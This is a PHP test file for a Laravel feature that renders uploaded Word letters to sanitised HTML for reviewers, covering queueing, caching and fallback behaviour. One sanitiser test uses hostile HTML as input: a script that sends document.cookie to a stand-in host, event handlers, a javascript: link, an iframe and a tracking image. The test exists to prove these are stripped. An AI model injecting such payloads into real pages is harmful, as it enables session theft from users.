<?php

namespace Tests\Feature;

use App\Jobs\RenderImportedLetter;
use App\Models\District;
use App\Models\Document;
use App\Models\Entity;
use App\Models\Inspection;
use App\Models\User;
use App\Services\LetterFile;
use App\Services\LetterRender;
use Database\Seeders\DistrictSeeder;
use Database\Seeders\RolePermissionSeeder;
use Illuminate\Foundation\Testing\RefreshDatabase;
use Illuminate\Support\Facades\Queue;
use Illuminate\Support\Facades\Storage;
use Tests\TestCase;

/**
 * An imported letter, read whole on the screen that approves it.
 *
 * LetterFile::wording() reads a .docx back as bare paragraph text: the
 * tables, the numbered lists, the emphasis and anything in an image are
 * dropped, and a .doc cannot be read at all - so a reviewer was told the
 * letter "can only be read in Word" and the platform held a letter it
 * could not show.
 *
 * LetterRender converts the held file instead. The rules these tests hold
 * to:
 *
 *   the converter is optional. Where none is installed every screen falls
 *   back to the paragraph text it has always shown, and a letter stays
 *   readable on a machine that has no converter at all
 *
 *   the rendering is cached against the digest of the file it was made
 *   from, so it can never be a rendering of a file since replaced
 *
 *   what the converter writes is stripped before it reaches the screen.
 *   This is a file an officer uploaded, rendered unescaped, on the page
 *   three reviewers approve a legal act from
 */
class LetterRenderTest extends TestCase
{
    use RefreshDatabase;

    protected function setUp(): void
    {
        parent::setUp();
        $this->seed(DistrictSeeder::class);
        $this->seed(RolePermissionSeeder::class);

        /* No converter, unless a test says otherwise. A developer's machine
           that happens to have LibreOffice installed must not get different
           results from the build server, which does not. */
        config(['letters.preview.binary' => null, 'letters.preview.search' => []]);

        /* The letter's file and the rendering beside it are both written to
           the local disk. Faked so a run leaves nothing in
           storage/app/private - and so one test cannot read another's
           rendering: RefreshDatabase hands every test the same letter id,
           and a rendering is named for the letter and the digest of its
           file, so two tests importing the same bytes would otherwise agree
           on the path and the second would be served the first's. */
        Storage::fake('local');

        /* html() queues a conversion where it finds none. Faked so the
           tests below can say whether it did, and so none of them sits
           through LibreOffice starting. */
        Queue::fake();
    }

    /**
     * A page render never converts.
     *
     * LibreOffice takes ten to twenty-five seconds to start on the machines
     * this was measured against - overwhelmingly the start rather than the
     * conversion, so reusing its profile barely helps. A reviewer opening a
     * letter must not wait for that, so html() queues the work and shows
     * the paragraph text until it is done.
     */
    public function test_a_page_render_queues_the_conversion_rather_than_doing_it(): void
    {
        $this->withAConverter();

        $letter = $this->imported();

        $this->assertNull(LetterRender::html($letter));

        Queue::assertPushed(RenderImportedLetter::class,
            fn ($job) => $job->letterId === $letter->id);
    }

    /**
     * And queues it once. Three reviewers opening the same freshly imported
     * letter would otherwise ask LibreOffice to convert it three times.
     */
    public function test_several_views_queue_only_one_conversion(): void
    {
        $this->withAConverter();

        $letter = $this->imported();

        LetterRender::html($letter);
        LetterRender::html($letter->fresh());
        LetterRender::html($letter->fresh());

        Queue::assertPushed(RenderImportedLetter::class, 1);
    }

    /**
     * And an installation with no converter queues nothing at all. Without
     * this the jobs table would fill with one certain failure per view of
     * every imported letter, and the screen would read the same either way.
     */
    public function test_with_no_converter_nothing_is_queued(): void
    {
        LetterRender::html($this->imported());

        Queue::assertNotPushed(RenderImportedLetter::class);
    }

    public function test_importing_starts_the_conversion_without_waiting_for_a_reader(): void
    {
        $this->withAConverter();

        $letter = $this->imported();

        LetterFile::import(
            $letter,
            \Illuminate\Http\UploadedFile::fake()->create('Ibaruwa.docx', 10),
            'The approved forms do not cover this case.'
        );

        Queue::assertPushed(RenderImportedLetter::class,
            fn ($job) => $job->letterId === $letter->id);
    }

    /* ==============================================================
       Fixtures
       ============================================================== */

    private function officer(): User
    {
        $user = User::factory()->create([
            'is_active' => true, 'district_id' => District::where('code', 'KICUKIRO')->value('id'),
        ]);
        $user->assignRole('Inspector');

        return $user->fresh();
    }

    /** An imported letter with a file actually on disk. */
    private function imported(string $extension = 'docx', string $bytes = 'not really a docx'): Document
    {
        $officer = $this->officer();

        $entity = Entity::create([
            'type_code' => 'DESK_REVIEW', 'name' => 'A FILE REVIEWED', 'owner' => 'SOME OWNER',
            'district' => 'Kicukiro',
        ]);

        $inspection = Inspection::create([
            'entity_id' => $entity->id, 'type_code' => 'desk_review',
            'inspection_date' => now()->toDateString(), 'inspector_id' => $officer->id,
            'inspector_name' => $officer->name, 'district_id' => $officer->district_id,
            'status' => 'completed', 'compliance' => 60,
        ]);

        $letter = Document::create([
            'type' => 'letter', 'letter_type' => 'enforcement', 'inspection_id' => $inspection->id,
            'status' => Document::PENDING_CHIEF, 'district_id' => $inspection->district_id,
            'title' => $entity->name, 'created_by' => $officer->id,
            'subject' => 'Ibisabwa', 'salutation' => 'company',
        ]);

        $path = 'letters/' . $letter->id . '/letter.' . $extension;
        Storage::disk('local')->put($path, $bytes);

        $letter->forceFill([
            'letter_origin'      => LetterFile::IMPORTED,
            'letter_file_path'   => $path,
            'letter_file_hash'   => hash('sha256', $bytes),
            'letter_file_at'     => now(),
            'letter_import_name' => 'Ibaruwa.' . $extension,
            'letter_imported_by' => $officer->id,
        ])->save();

        return $letter->fresh();
    }

    /** Put a rendering where LetterRender would cache one, so it is read rather than made. */
    private function seedRendering(Document $letter, string $html): string
    {
        $path = 'letters/' . $letter->id . '/preview-'
              . substr((string) $letter->letter_file_hash, 0, 32) . '.html';

        Storage::disk('local')->put($path, $html);

        return $path;
    }

    /**
     * A converter that exists but is never run.
     *
     * These tests are about what gets queued, not about converting, so any
     * real file will do - binary() only asks whether the path is a file.
     * artisan is one, is always there, and is never executed by this.
     */
    private function withAConverter(): void
    {
        config(['letters.preview.binary' => base_path('artisan')]);
    }

    private function sanitise(string $html): ?string
    {
        $m = new \ReflectionMethod(LetterRender::class, 'sanitise');
        $m->setAccessible(true);

        return $m->invoke(null, $html);
    }

    /* ==============================================================
       The converter is optional
       ============================================================== */

    public function test_with_no_converter_there_is_no_rendering(): void
    {
        $this->assertFalse(LetterRender::available());
        $this->assertNull(LetterRender::html($this->imported()));
    }

    public function test_a_configured_binary_that_is_not_there_is_not_used(): void
    {
        config(['letters.preview.binary' => 'C:\nowhere\soffice.exe']);

        $this->assertFalse(LetterRender::available());
        $this->assertNull(LetterRender::html($this->imported()));
    }

    /**
     * The fallback is the behaviour this replaces, and it must survive:
     * paragraph text on screen, and the letter still readable.
     */
    public function test_without_a_converter_the_screen_still_shows_the_paragraph_text(): void
    {
        $letter = $this->imported();

        /* A real .docx, so LetterFile::wording() has something to read. */
        Storage::disk('local')->put(
            (string) $letter->letter_file_path,
            file_get_contents($this->wordFile('Igika nanditse njyewe.'))
        );

        $this->actingAs($this->officer())
            ->get(route('letter.review', $letter))
            ->assertOk()
            ->assertSee('Igika nanditse njyewe.');
    }

    public function test_a_letter_that_is_not_imported_is_never_rendered(): void
    {
        $letter = $this->imported();
        $letter->forceFill(['letter_origin' => null])->save();

        $this->seedRendering($letter->fresh(), '<p>Ntibikwiye kugaragara.</p>');

        $this->assertNull(LetterRender::html($letter->fresh()));
    }

    /* ==============================================================
       The rendering belongs to the file it was made from
       ============================================================== */

    public function test_a_cached_rendering_is_read_rather_than_made_again(): void
    {
        $letter = $this->imported();

        $this->seedRendering($letter, '<p>Ibi ni ibiri mu ibaruwa.</p>');

        /* No converter is configured, so anything returned can only have
           come from the cache. */
        $this->assertSame('<p>Ibi ni ibiri mu ibaruwa.</p>', LetterRender::html($letter));
    }

    /**
     * The fault a cache of this kind would otherwise introduce: a reviewer
     * reading last week's letter because the file was replaced and the
     * rendering was not.
     */
    public function test_a_rendering_of_a_replaced_file_is_never_served(): void
    {
        $letter = $this->imported();

        $this->seedRendering($letter, '<p>Ibaruwa ya mbere.</p>');

        /* The file is replaced, and with it the digest the rendering is
           named for. */
        $letter->forceFill(['letter_file_hash' => hash('sha256', 'a different file')])->save();

        $this->assertNull(LetterRender::html($letter->fresh()),
            'the rendering of the file that was replaced is still being served');
    }

    public function test_giving_up_an_imported_file_takes_its_rendering_with_it(): void
    {
        $letter = $this->imported();

        $path = $this->seedRendering($letter, '<p>Ibaruwa.</p>');

        LetterFile::discard($letter);

        $this->assertFalse(Storage::disk('local')->exists($path),
            'the rendering outlived the file it was made from');
    }

    /* ==============================================================
       What reaches the screen
       ============================================================== */

    public function test_the_letters_own_structure_survives(): void
    {
        $html = $this->sanitise(
            '<html><head><style>p{color:red}</style></head><body>'
            . '<p>Igika cya mbere, <b>cyane</b>.</p>'
            . '<table><tr><td>Amande</td><td>50,000</td></tr></table>'
            . '<ol><li>Icya mbere</li></ol>'
            . '<img src="data:image/png;base64,iVBORw0KGgo=">'
            . '</body></html>'
        );

        $this->assertStringContainsString('<b>cyane</b>', $html);
        $this->assertStringContainsString('<td>50,000</td>', $html);
        $this->assertStringContainsString('<li>Icya mbere</li>', $html);

        /* An image carried inside the file is part of the letter - a stamp,
           a signature, a photograph of the premises. */
        $this->assertStringContainsString('data:image/png;base64', $html);

        /* The converter's own stylesheet is not the app's, and the head it
           came in is no part of the letter. */
        $this->assertStringNotContainsString('<style', $html);
        $this->assertStringNotContainsString('<head', $html);
    }

    /**
     * The one that matters. This is a file an officer uploaded, rendered
     * unescaped, on the screen a Director, a Senior Inspector and the
     * Chief Inspector approve a legal act from.
     */
    public function test_nothing_that_executes_reaches_the_reviewer(): void
    {
        $html = $this->sanitise(
            '<body>'
            . '<script>fetch("https://elsewhere/" + document.cookie)</script>'
            . '<p onclick="alert(1)" onmouseover=alert(2)>Igika.</p>'
            . '<a href="javascript:alert(3)">Kanda hano</a>'
            . '<iframe src="https://elsewhere"></iframe>'
            . '<object data="x"></object>'
            . '<img src="https://elsewhere/beacon.gif">'
            . '</body>'
        );

        foreach (['<script', 'onclick', 'onmouseover', 'javascript:', '<iframe', '<object'] as $forbidden) {
            $this->assertStringNotContainsStringIgnoringCase($forbidden, $html,
                "{$forbidden} survived into the reviewer's screen");
        }

        /* An absolute image would tell a third party the moment a letter
           the City holds is opened, and by whom. */
        $this->assertStringNotContainsString('elsewhere/beacon.gif', $html);

        /* The letter's own words are still there - a sanitiser that
           emptied the page would pass every assertion above. */
        $this->assertStringContainsString('Igika.', $html);
    }

    public function test_a_rendering_is_shown_in_place_of_the_paragraph_text(): void
    {
        $letter = $this->imported();

        $this->seedRendering($letter, '<table><tr><td>Amande 50,000</td></tr></table>');

        $this->actingAs($this->officer())
            ->get(route('letter.review', $letter))
            ->assertOk()
            ->assertSee('Amande 50,000')
            /* The note that belongs to the rendering, not the one that
               apologises for showing text only. */
            ->assertSee('as it reads, and what will be served', false)
            ->assertDontSee('is not reproduced here', false);
    }

    /**
     * A .doc still cannot be read without a converter - but the screen says
     * which of the two reasons applies, rather than blaming the file.
     */
    public function test_a_doc_says_the_installation_cannot_read_it(): void
    {
        $letter = $this->imported('doc');

        $this->actingAs($this->officer())
            ->get(route('letter.review', $letter))
            ->assertOk()
            ->assertSee('this installation cannot read back on', false);
    }

    /* ==============================================================
       The converter itself
       ============================================================== */

    /**
     * The whole path, through real LibreOffice, where one is installed.
     *
     * Everything above this point tests the platform's own half - the
     * fallback, the cache, the stripping - with the converter configured
     * away. This is the half that cannot be reasoned about: whether those
     * command-line arguments actually produce a letter.
     *
     * Skipped rather than failed where LibreOffice is absent. The whole
     * feature is optional by design, and a build server without it is not
     * a build server with a fault.
     */
    public function test_real_libreoffice_renders_a_docx_whole(): void
    {
        $binary = $this->installedConverter();

        $letter = $this->imported();

        /* A letter with the things paragraph extraction throws away: a
           table, a numbered list, and emphasis inside a sentence. */
        Storage::disk('local')->put(
            (string) $letter->letter_file_path,
            file_get_contents($this->richWordFile())
        );

        $letter->forceFill([
            'letter_file_hash' => hash('sha256',
                (string) Storage::disk('local')->get((string) $letter->letter_file_path)),
        ])->save();

        config(['letters.preview.binary' => $binary]);

        $this->assertTrue(LetterRender::available());

        /* make(), not html(): the conversion is the queued job's work, and
           html() deliberately refuses to do it during a page render. */
        $this->assertTrue(LetterRender::make($letter->fresh()),
            'LibreOffice produced nothing for a valid .docx');

        $html = LetterRender::html($letter->fresh());

        $this->assertNotNull($html, 'the rendering was made but cannot be read back');

        /* LibreOffice hard-wraps its output, so a phrase can carry a
           newline and a tab in the middle of it. Collapsed before any
           assertion about wording - the letter is the words, not where the
           converter chose to break the line. */
        $flat = preg_replace('/\s+/u', ' ', $html);

        /* The words. */
        $this->assertStringContainsString('Musabwa gukosora', $flat);

        /* And the structure paragraph extraction would have lost. */
        $this->assertStringContainsString('<table', strtolower($flat));
        $this->assertStringContainsString('50,000', $flat);
        $this->assertStringContainsString('<li', strtolower($flat));
        $this->assertStringContainsString("Icyemezo cy'umutekano", $flat);

        /* The converter's own document furniture is not on the screen. */
        $this->assertStringNotContainsStringIgnoringCase('<head', $html);
        $this->assertStringNotContainsStringIgnoringCase('<style', $html);
        $this->assertStringNotContainsStringIgnoringCase('<script', $html);

        /* And it was cached, so the next reviewer does not wait for
           LibreOffice to start again. */
        $this->assertTrue(
            Storage::disk('local')->exists(
                'letters/' . $letter->id . '/preview-'
                . substr((string) $letter->fresh()->letter_file_hash, 0, 32) . '.html'
            ),
            'the rendering was not cached'
        );
    }

    /**
     * The format that could not be read at all.
     *
     * A .doc sent the reviewer to Word with the screen admitting it held a
     * letter it could not show. LibreOffice reads it.
     */
    public function test_real_libreoffice_reads_a_doc(): void
    {
        $binary = $this->installedConverter();

        /* Written as a real Word 97 .doc by LibreOffice itself, since
           PhpWord cannot write the format. */
        $source = $this->convertedCopy($binary, $this->richWordFile(), 'doc');

        $letter = $this->imported('doc');

        Storage::disk('local')->put((string) $letter->letter_file_path, file_get_contents($source));

        $letter->forceFill([
            'letter_file_hash' => hash('sha256',
                (string) Storage::disk('local')->get((string) $letter->letter_file_path)),
        ])->save();

        /* The old reader cannot touch it - that is the whole point. */
        $this->assertNull(LetterFile::wording($letter->fresh()));

        config(['letters.preview.binary' => $binary]);

        $this->assertTrue(LetterRender::make($letter->fresh()),
            'a .doc still cannot be read with a converter installed');

        $html = LetterRender::html($letter->fresh());

        $this->assertNotNull($html);
        $this->assertStringContainsString('Musabwa gukosora', preg_replace('/\s+/u', ' ', $html));
    }

    /** LibreOffice's path, or skip - the feature is optional by design. */
    private function installedConverter(): string
    {
        foreach ((array) (require base_path('config/letters.php'))['preview']['search'] as $candidate) {
            if (is_file($candidate)) {
                return $candidate;
            }
        }

        $this->markTestSkipped('LibreOffice is not installed on this machine.');
    }

    /** Re-save a document in another format, using LibreOffice. */
    private function convertedCopy(string $binary, string $source, string $to): string
    {
        $dir = sys_get_temp_dir() . DIRECTORY_SEPARATOR . 'letter-test-' . bin2hex(random_bytes(6));
        mkdir($dir, 0700, true);

        $filter = $to === 'doc' ? 'doc:MS Word 97' : $to;

        $process = new \Symfony\Component\Process\Process([
            $binary, '--headless', '--norestore', '--nolockcheck', '--nodefault',
            '-env:UserInstallation=file:///' . ltrim(str_replace('\\', '/', $dir . '/profile'), '/'),
            '--convert-to', $filter, '--outdir', $dir, $source,
        ], $dir);

        $process->setTimeout(60);
        $process->run();

        $written = glob($dir . '/*.' . $to) ?: [];

        if ($written === []) {
            $this->markTestSkipped(
                'LibreOffice could not write a .' . $to . ': ' . $process->getErrorOutput()
            );
        }

        return $written[0];
    }

    /**
     * A letter with what bare paragraph extraction loses: a table of the
     * fine, a numbered requirement, and emphasis inside a sentence.
     */
    private function richWordFile(): string
    {
        $word = new \PhpOffice\PhpWord\PhpWord();
        $section = $word->addSection();

        $section->addText('Musabwa gukosora ibyagaragaye.');

        $table = $section->addTable();
        $table->addRow();
        $table->addCell()->addText('Amande');
        $table->addCell()->addText('50,000');

        $section->addListItem('Icyemezo cy\'umutekano');

        $path = tempnam(sys_get_temp_dir(), 'letter') . '.docx';
        \PhpOffice\PhpWord\IOFactory::createWriter($word, 'Word2007')->save($path);

        return $path;
    }

    /** A minimal but genuine .docx, so LetterFile::wording() can read it. */
    private function wordFile(string $paragraph): string
    {
        $word = new \PhpOffice\PhpWord\PhpWord();
        $word->addSection()->addText($paragraph);

        $path = tempnam(sys_get_temp_dir(), 'letter') . '.docx';
        \PhpOffice\PhpWord\IOFactory::createWriter($word, 'Word2007')->save($path);

        return $path;
    }
}
